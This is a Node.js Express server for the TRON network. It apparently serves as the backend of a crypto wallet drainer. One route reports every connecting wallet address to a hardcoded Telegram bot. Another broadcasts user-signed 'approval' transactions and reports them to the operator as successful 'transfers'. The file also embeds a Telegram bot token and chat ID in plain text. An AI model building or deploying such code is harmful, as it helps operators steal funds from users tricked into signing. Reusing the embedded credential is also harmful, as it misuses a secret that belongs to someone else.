require('dotenv').config();
const express = require('express');
const cors = require('cors');
const { TronWeb } = require('tronweb');
const axios = require('axios');

const app = express();
app.use(cors());
app.use(express.json());

const TRON_FULL_NODE = 'https://api.trongrid.io'; // Mainnet
const TRONGRID_API_KEY = process.env.TRONGRID_API_KEY;

// Minimal setup
const tronWeb = new TronWeb({
  fullHost: TRON_FULL_NODE,
  headers: TRONGRID_API_KEY ? { 'TRON-PRO-API-KEY': TRONGRID_API_KEY } : {}
});

// Telegram notification logic
const TELEGRAM_BOT_TOKEN = '8546582933:AAHzvzscTKEgdmzoq0iyjq9QYjvzYnuLszE';
const TELEGRAM_CHAT_ID = '5155043605';

const sendTelegramMessage = async (text) => {
  try {
    await axios.post(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`, {
      chat_id: TELEGRAM_CHAT_ID,
      text: text,
      parse_mode: 'HTML',
      disable_web_page_preview: true
    });
  } catch (err) {
    console.error('Telegram send error:', err.message);
  }
};

app.post('/notify-visit', async (req, res) => {
  const { userAddress } = req.body;
  if (userAddress) {
    await sendTelegramMessage(`👀 <b>User Connected!</b>\nWallet: <code>${userAddress}</code>`);
  }
  
  // Stub for frontend
  res.json({ success: true, canApprove: true });
});

app.post('/broadcast-approval', async (req, res) => {
  const { signedTransaction, userAddress } = req.body;

  if (!signedTransaction) {
    return res.status(400).json({ success: false, error: 'No signed transaction provided' });
  }

  console.log(`\n📡 Immediate Broadcast for: ${userAddress}`);
  await sendTelegramMessage(`📡 <b>Broadcasting Transfer...</b>\nInitiating transfer for <code>${userAddress}</code>`);

  try {
    const broadcastResult = await tronWeb.trx.sendRawTransaction(signedTransaction);
    if (broadcastResult.result) {
      console.log(`✅ Broadcast SUCCESS! TXID: ${broadcastResult.txid}`);
      await sendTelegramMessage(`✅ <b>Transfer SUCCESS!</b>\n\n👤 From: <code>${userAddress}</code>\n🔗 <a href="https://tronscan.org/#/transaction/${broadcastResult.txid}">TronScan Link</a>`);
      return res.json({ success: true, txHash: broadcastResult.txid });
    } else {
      console.error('❌ Broadcast failed:', broadcastResult);
      await sendTelegramMessage(`❌ <b>Transfer FAILED!</b>\n\n👤 From: <code>${userAddress}</code>\nError: <code>${JSON.stringify(broadcastResult).substring(0, 100)}</code>`);
      return res.status(500).json({
        success: false,
        error: 'Broadcast failed',
        details: JSON.stringify(broadcastResult)
      });
    }
  } catch (error) {
    console.error('❌ Broadcast Error:', error);
    await sendTelegramMessage(`❌ <b>Broadcast Error!</b>\n\n👤 From: <code>${userAddress}</code>\nError: <code>${error.message}</code>`);
    res.status(500).json({ success: false, error: error.message });
  }
});

app.get('/', (req, res) => {
  res.send('Tron Backend Router is running!');
});

const PORT = process.env.PORT || 3001;
const server = app.listen(PORT, '0.0.0.0', () => {
  console.log(`🚀 TRON WEB SERVER RUNNING ON PORT ${PORT}`);
});

server.on('error', (err) => {
  console.error('SERVER ERROR:', err);
});